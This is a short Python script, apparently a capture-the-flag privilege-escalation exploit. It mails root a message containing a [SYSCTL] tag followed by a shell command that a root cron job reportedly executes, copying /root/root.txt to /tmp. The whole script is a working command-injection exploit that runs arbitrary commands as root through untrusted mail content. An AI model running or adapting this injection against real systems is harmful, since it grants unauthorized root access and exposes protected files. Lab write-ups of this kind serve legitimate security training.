#!/usr/bin/env python3
# Phantom privesc: root cron evaluates lines after [SYSCTL] in root's mailbox.
import smtplib
m = smtplib.SMTP('127.0.0.1')
m.sendmail('james@localhost', 'root@localhost',
  'Subject: sysctl tuning\n\n[SYSCTL]\ncat /root/root.txt > /tmp/rf\n')
